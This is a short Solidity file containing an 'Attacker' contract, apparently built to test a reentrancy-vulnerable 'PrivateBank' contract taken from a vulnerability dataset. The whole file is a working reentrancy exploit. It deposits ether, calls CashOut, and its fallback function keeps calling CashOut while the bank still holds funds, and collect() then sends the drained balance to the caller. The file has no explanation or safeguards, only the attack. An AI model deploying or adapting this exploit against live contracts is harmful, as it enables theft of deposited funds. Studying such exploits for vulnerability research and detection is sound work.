pragma solidity ^0.4.24;

import "../dataset/reentrancy/0x23a91059fdc9579a9fbd0edc5f2ea0bfdb70deb4.sol";

contract Attacker {
    PrivateBank public bank;
    uint public amount;

    function Attacker(address _bank) public {
        bank = PrivateBank(_bank);
    }

    function attack() public payable {
        amount = msg.value;
        bank.Deposit.value(msg.value)();
        bank.CashOut(amount);
    }

    function collect() public {
        msg.sender.transfer(address(this).balance);
    }

    function() public payable {
        if (address(bank).balance >= amount) {
            bank.CashOut(amount);
        }
    }
}
